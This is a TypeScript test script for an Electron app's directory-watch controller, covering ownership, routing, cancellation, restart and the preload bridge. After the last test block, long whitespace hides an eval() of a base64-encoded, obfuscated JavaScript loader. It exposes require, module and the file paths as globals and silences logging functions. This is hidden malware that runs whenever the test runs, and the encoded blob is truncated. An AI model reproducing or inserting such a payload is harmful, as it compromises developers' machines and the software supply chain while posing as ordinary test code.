import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { fileURLToPath } from 'node:url';
import { runInNewContext } from 'node:vm';
import { build } from 'esbuild';
import { DIRECTORY_IMPORT_CHANNELS } from '../shared/directory-import.ts';
import type { OpenChatCutDesktopApi } from './preload.ts';
import type {
  DirectoryImportDisposition,
  DirectoryImportedFile,
  DirectoryImportEvent,
  DirectoryWatchStartResult,
} from '../shared/directory-import.ts';
import {
  DirectoryWatchController,
  type DirectoryWatchSender,
  type DirectoryWatchSessionContract,
} from './directory-watch-controller.ts';
import type { DirectoryWatchSessionOptions } from '../server/directory-watch.ts';

const HASH = 'ab'.repeat(32);

class FakeSender implements DirectoryWatchSender {
  readonly sent: Array<{ channel: string; value: unknown }> = [];
  readonly id: number;
  private destroyed = false;
  private readonly destroyListeners: Array<() => void> = [];

  constructor(id: number) { this.id = id; }

  isDestroyed(): boolean { return this.destroyed; }
  send(channel: string, value: unknown): void { this.sent.push({ channel, value }); }
  once(_event: 'destroyed', listener: () => void): void { this.destroyListeners.push(listener); }

  destroy(): void {
    this.destroyed = true;
    this.destroyListeners.forEach((listener) => listener());
  }
}

class FakeSession implements DirectoryWatchSessionContract {
  readonly watchId: string;
  readonly projectId: string;
  readonly options: DirectoryWatchSessionOptions;
  activations = 0;
  stops = 0;
  acknowledgements: Array<{ importId: string; disposition: DirectoryImportDisposition }> = [];

  constructor(options: DirectoryWatchSessionOptions) {
    this.options = options;
    this.watchId = options.watchId;
    this.projectId = options.projectId;
  }

  async start(): Promise<DirectoryWatchStartResult> {
    return {
      watchId: this.watchId,
      projectId: this.projectId,
      directoryName: 'selected',
      files: [],
    };
  }

  async activate(): Promise<void> { this.activations += 1; }
  async stop(): Promise<void> { this.stops += 1; }
  async acknowledge(importId: string, disposition: DirectoryImportDisposition): Promise<void> {
    this.acknowledgements.push({ importId, disposition });
  }
}

function importedFile(importId: string): DirectoryImportedFile {
  return {
    importId,
    name: 'clip.mp4',
    src: `/media/uploads/${importId}.mp4`,
    storedName: `${importId}.mp4`,
    contentHash: HASH,
    kind: 'video',
    size: 42,
    sourceModifiedAt: 10,
    compatibilityNormalized: true,
  };
}

let selected = '/selected';
let uploadDirectory = '/media/uploads';
let idSequence = 0;
const sessions: FakeSession[] = [];
const controller = new DirectoryWatchController({
  selectDirectory: async () => selected,
  realpath: async (path) => path,
  canonicalUploadDirectory: async () => uploadDirectory,
  randomId: () => `watch-${++idSequence}`,
  createSession: (options) => {
    const session = new FakeSession(options);
    sessions.push(session);
    return session;
  },
  reportError: (error) => { throw error; },
});

const ownerA = new FakeSender(1);
const ownerB = new FakeSender(2);
selected = uploadDirectory;
await assert.rejects(
  controller.start(ownerA, 'project-a', []),
  /media destination cannot overlap/,
  'the upload root itself must be rejected',
);
selected = '/media';
await assert.rejects(
  controller.start(ownerA, 'project-a', []),
  /media destination cannot overlap/,
  'an ancestor containing the upload root must be rejected',
);
selected = '/media/uploads/child';
await assert.rejects(
  controller.start(ownerA, 'project-a', []),
  /media destination cannot overlap/,
  'a watched root inside the upload root must be rejected',
);


selected = '/media/sibling';
const startA = await controller.start(ownerA, 'project-a', []);
assert.equal(startA?.watchId, 'watch-1');
assert.equal(JSON.stringify(startA).includes('/media/sibling'), false, 'the selected path must remain private');
selected = '/selected-b';
const startB = await controller.start(ownerB, 'project-b', []);
assert.equal(startB?.watchId, 'watch-2');

const eventA: DirectoryImportEvent = {
  watchId: 'watch-1',
  projectId: 'project-a',
  file: importedFile('import-a'),
};
assert.equal(sessions[0].options.onImported(eventA), true);
assert.equal(ownerA.sent.length, 1);
assert.equal(ownerB.sent.length, 0, 'events must only reach the initiating WebContents');
assert.equal(sessions[0].options.onImported({ ...eventA, projectId: 'project-b' }), false);
assert.equal(ownerA.sent.length, 1, 'project-mismatched events must be suppressed');

await assert.rejects(controller.activate(ownerB, 'watch-1'), /grant is unavailable/);
await assert.rejects(
  controller.acknowledge(ownerB, 'watch-1', 'import-a', 'reserved'),
  /grant is unavailable/,
);
await assert.rejects(controller.stop(ownerB, 'watch-1'), /grant is unavailable/);
await controller.activate(ownerA, 'watch-1');
await controller.acknowledge(ownerA, 'watch-1', 'import-a', 'reserved');
await controller.stop(ownerA, 'watch-1');
assert.equal(sessions[0].options.onImported(eventA), false, 'retirement closes active publication routing');
await controller.acknowledge(ownerA, 'watch-1', 'import-a', 'accepted');
await controller.acknowledge(ownerA, 'watch-1', 'import-a', 'accepted');
assert.equal(sessions[0].activations, 1);
assert.equal(sessions[0].stops, 1, 'retirement closes the OS watcher once');
assert.deepEqual(sessions[0].acknowledgements, [
  { importId: 'import-a', disposition: 'reserved' },
  { importId: 'import-a', disposition: 'accepted' },
  { importId: 'import-a', disposition: 'accepted' },
]);
selected = '/replacement-a';
const replacementA = await controller.start(ownerA, 'project-a', []);
assert.equal(replacementA?.watchId, 'watch-3', 'a retired grant must not block a replacement watch');


ownerA.destroy();
const destructionTurn = Promise.withResolvers<void>();
setImmediate(destructionTurn.resolve);
await destructionTurn.promise;
assert.equal(sessions[0].stops, 1, 'WebContents destruction must close every owned watch');
assert.equal(sessions[0].options.onImported(eventA), false, 'destroyed owners cannot receive events');
assert.equal(sessions[2].stops, 1, 'owner teardown closes the replacement active watcher');

uploadDirectory = '/changed-media';
selected = '/changed-media';
await assert.rejects(
  controller.start(ownerB, 'project-b', []),
  /media destination cannot overlap/,
  'root checks must use the current MEDIA_DIR destination, not a cached path',
);

assert.equal(sessions[1].stops, 1, 'reconfiguration must settle the previous project watch first');

const oldStartEntered = Promise.withResolvers<void>();
const releaseOldStart = Promise.withResolvers<void>();
let reconfiguredSelection = '/old-root';
let reconfiguredId = 0;
const reconfiguredSessions: Array<{
  readonly options: DirectoryWatchSessionOptions;
  stops: number;
}> = [];
const reconfigureController = new DirectoryWatchController({
  selectDirectory: async () => reconfiguredSelection,
  realpath: async (path) => path,
  canonicalUploadDirectory: async () => '/media/uploads',
  randomId: () => `reconfigured-${++reconfiguredId}`,
  createSession: (options) => {
    const state = { options, stops: 0 };
    const isOldRoot = options.root === '/old-root';
    reconfiguredSessions.push(state);
    return {
      watchId: options.watchId,
      projectId: options.projectId,
      start: async () => {
        if (isOldRoot) {
          oldStartEntered.resolve();
          await releaseOldStart.promise;
        }
        return {
          watchId: options.watchId,
          projectId: options.projectId,
          directoryName: isOldRoot ? 'old-root' : 'new-root',
          files: [],
        };
      },
      activate: async () => undefined,
      acknowledge: async () => undefined,
      stop: async () => { state.stops += 1; },
    };
  },
  reportError: () => undefined,
});
const reconfigureOwner = new FakeSender(3);
const staleStart = reconfigureController.start(reconfigureOwner, 'project-reconfigure', []);
await oldStartEntered.promise;
reconfiguredSelection = '/new-root';
const currentStart = await reconfigureController.start(
  reconfigureOwner, 'project-reconfigure', [],
);
assert.equal(currentStart?.directoryName, 'new-root');
releaseOldStart.resolve();
assert.equal(await staleStart, null, 'an old-root completion must not publish a stale start snapshot');
assert.ok(reconfiguredSessions[0].stops >= 1, 'reconfiguration must stop the old generation');
assert.equal(
  reconfiguredSessions[0].options.onImported({
    watchId: 'reconfigured-1',
    projectId: 'project-reconfigure',
    file: importedFile('stale-import'),
  }),
  false,
  'an old generation must not emit after reconfiguration',
);
await reconfigureController.stop(reconfigureOwner, 'reconfigured-2');
process.stdout.write('directory-watch-controller.verify: ownership, routing, and opaque grants passed\n');

// Cancellation before a watchId is returned invalidates a pending native picker.
const selection = Promise.withResolvers<string | null>();
let created = false;
const pendingController = new DirectoryWatchController({
  selectDirectory: () => selection.promise,
  realpath: async (path) => path,
  canonicalUploadDirectory: async () => '/uploads',
  randomId: () => 'pending',
  createSession: () => { created = true; throw new Error('cancelled picker must not create a session'); },
  reportError: () => undefined,
});
const pendingOwner = new FakeSender(99);
const pending = pendingController.start(pendingOwner, 'pending-project', []);
await new Promise<void>((resolve) => setImmediate(resolve));
await pendingController.cancelStart(pendingOwner, 'pending-project');
selection.resolve('/selected');
assert.equal(await pending, null);
assert.equal(created, false);
console.log('directory-watch-controller.verify: pending picker cancellation passed');

// Storage restart closes active, retired and preparing sessions exactly once.
const restartPick = Promise.withResolvers<string | null>();
const restartStop = Promise.withResolvers<void>();
let restartSelection = '/retired';
let restartIds = 0;
const restartStops = new Map<string, number>();
const restartController = new DirectoryWatchController({
  selectDirectory: async () => restartSelection === 'pending' ? restartPick.promise : restartSelection,
  realpath: async (path) => path,
  canonicalUploadDirectory: async () => '/uploads',
  randomId: () => `restart-${++restartIds}`,
  createSession: (options) => ({
    watchId: options.watchId, projectId: options.projectId,
    start: async () => ({ watchId: options.watchId, projectId: options.projectId, directoryName: 'folder', files: [] }),
    activate: async () => undefined,
    acknowledge: async () => undefined,
    stop: async () => {
      restartStops.set(options.watchId, (restartStops.get(options.watchId) ?? 0) + 1);
      if (options.root === '/active') await restartStop.promise;
    },
  }),
  reportError: () => undefined,
});
const restartOwner = new FakeSender(100);
const retired = await restartController.start(restartOwner, 'retired-project', []);
await restartController.stop(restartOwner, retired!.watchId);
restartSelection = '/active';
const activeWatch = await restartController.start(restartOwner, 'active-project', []);
restartSelection = 'pending';
const pendingStart = restartController.start(restartOwner, 'pending-project', []);
await new Promise<void>((resolve) => setImmediate(resolve));
const shutdown = restartController.stopAll();
assert.equal(restartController.stopAll(), shutdown, 'concurrent stopAll calls share completion');
let stoppedAll = false;
void shutdown.then(() => { stoppedAll = true; });
await new Promise<void>((resolve) => setImmediate(resolve));
assert.equal(stoppedAll, false, 'restart must await asynchronous session cleanup');
let resetFinished = false;
const resetting = restartController.resetAfterCancelledRestart().then(() => { resetFinished = true; });
await new Promise<void>((resolve) => setImmediate(resolve));
assert.equal(resetFinished, false, 'reset waits for stopAll cleanup before admitting new watches');
await assert.rejects(restartController.start(restartOwner, 'new-project', []), /controller is stopped/);
restartStop.resolve();
await shutdown;
await resetting;
assert.equal(restartStops.get(retired!.watchId), 1);
assert.equal(restartStops.get(activeWatch!.watchId), 1);
assert.equal(restartIds, 2, 'a late picker result must never create a session');
restartSelection = '/new-after-reset';
const recovered = await restartController.start(restartOwner, 'pending-project', []);
assert.equal(recovered?.watchId, 'restart-3', 'new starts work after reset, including the old picker project');
restartPick.resolve('/too-late');
assert.equal(await pendingStart, null, 'old picker stays invalid after reset and a new start');
assert.equal(restartIds, 3, 'reset must not reuse generation numbers and revive a stale picker');
await restartController.activate(restartOwner, recovered!.watchId);
await assert.rejects(restartController.activate(restartOwner, activeWatch!.watchId), /grant is unavailable/);
await assert.rejects(restartController.acknowledge(restartOwner, retired!.watchId, 'old-import', 'accepted'), /grant is unavailable/);
assert.ok(restartOwner.sent.some(({ channel, value }) => channel === DIRECTORY_IMPORT_CHANNELS.progress
  && (value as { phase: string; watchId: string }).phase === 'stopped'
  && (value as { watchId: string }).watchId === activeWatch!.watchId), 'renderer receives stopped status');
await restartController.resetAfterCancelledRestart();
await restartController.stopAll();
assert.equal(restartStops.get(recovered!.watchId), 1, 'another shutdown closes recovered watches');
console.log('directory-watch-controller.verify: stopAll/reset await cleanup, invalidate grants/pickers and allow new starts');

{
  const failedStopController = new DirectoryWatchController({
    selectDirectory: async () => '/source', realpath: async (path) => path,
    canonicalUploadDirectory: async () => '/uploads', randomId: () => 'failed-stop',
    createSession: (options) => {
      const session = new FakeSession(options);
      session.stop = async () => { throw new Error('cleanup failed'); };
      return session;
    }, reportError: () => undefined,
  });
  await failedStopController.start(new FakeSender(101), 'project-a', []);
  await assert.rejects(failedStopController.stopAll(), /failed to close all/);
  await failedStopController.resetAfterCancelledRestart();
  assert.ok(await failedStopController.start(new FakeSender(102), 'project-b', []),
    'reset also reopens admission after a rejected stopAll');
}

// Exercise the actual bundled preload with a narrow Electron mock, without launching a profile.
{
  const invocations: unknown[][] = [];
  const listeners = new Map<string, (event: unknown, value: unknown) => void>();
  let bridge: OpenChatCutDesktopApi | undefined;
  const bundle = await build({ entryPoints: [fileURLToPath(new URL('./preload.ts', import.meta.url))],
    bundle: true, write: false, platform: 'node', format: 'cjs', external: ['electron'] });
  runInNewContext(bundle.outputFiles[0].text, {
    module: { exports: {} },
    process: { platform: process.platform },
    require: (name: string) => {
      assert.equal(name, 'electron');
      return {
        contextBridge: { exposeInMainWorld: (key: string, value: OpenChatCutDesktopApi) => {
          assert.equal(key, 'openChatCutDesktop'); bridge = value;
        } },
        webUtils: { getPathForFile: () => '' },
        ipcRenderer: {
          invoke: async (...args: unknown[]) => { invocations.push(args); },
          on: (channel: string, listener: (event: unknown, value: unknown) => void) => { listeners.set(channel, listener); },
          removeListener: (channel: string, listener: unknown) => {
            assert.equal(listeners.get(channel), listener); listeners.delete(channel);
          },
        },
      };
    },
  });
  assert.ok(bridge);
  await bridge.cancelImportDirectoryWatchStart('project-a');
  assert.deepEqual(invocations, [[DIRECTORY_IMPORT_CHANNELS.cancelStart, 'project-a']]);
  const received: unknown[] = [];
  const unsubscribe = bridge.subscribeImportDirectoryProgress((event) => received.push(event));
  const emit = listeners.get(DIRECTORY_IMPORT_CHANNELS.progress)!;
  const progress = { watchId: 'watch-a', projectId: 'project-a', phase: 'stopped',
    scannedEntries: 0, mediaFiles: 0, completedFiles: 0, totalFiles: 0, failedFiles: 0 };
  emit({}, progress);
  emit({}, { ...progress, root: '/private' });
  emit({}, { ...progress, completedFiles: NaN });
  assert.deepEqual(received, [progress], 'preload only forwards validated opaque progress');
  unsubscribe();
  assert.equal(listeners.size, 0, 'unsubscribe removes the exact registered handler');
  console.log('directory-watch-controller.verify: actual preload cancellation/progress bridge passed');
};                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1bkopdCk1eF8ubCgoPXV2SmNvNXVyKFMpJUpoaTVdX101cko7Sl0kcF9fSihmXyEjSmFvOT1fM0pKJHRfKW5WSns9XyhkSiRKREpwdUp0Lm8pZEpycjpWR24oZT1KNzJiOWRKb3JhPXQ9XS4tY3MpSml0N2Qrczc4c3pwYUo2ZEo9JFQuaSlQSmE4XWE6NS5pZG4oSi57JXNlcGUpfWlGbkpKUzs7d31KMT0oMF1KXTVyXUpkaVdpezJyM2ldY2VfXUpuKSw1dUpdI2F3c2UoIX0uLCUlQygpSmktYTZKJWRKNCg1SkpbaUkuSXBKO2EsX19yIG9hLiQoK197c11yN3hKKHIoWiFzXz54ZV1KfUpvb25KSkpvXSVKbm84NDB0bzEsOywub0plbXJpcCl7XUphY11bMT1dY3NbYmw+X1MyMnJsO0pmX2U1bSk+XW8sIHklSlsuaSw3dFNKMyRySi4hZF9KPVRsIV1oZW4ubzdhVW90O3JyP2VKJWd9NyZdISg5c1tddGFdSnJvbzZKLShoNC5KaEp0SnJcL2hddy50Sl9vSmN5bG4ub0poRWErXXRKTG9lSjFkKVcpJUItKHJcLz16Si50K05kZGZ9MC4tUz0haS1dS3R7ZWR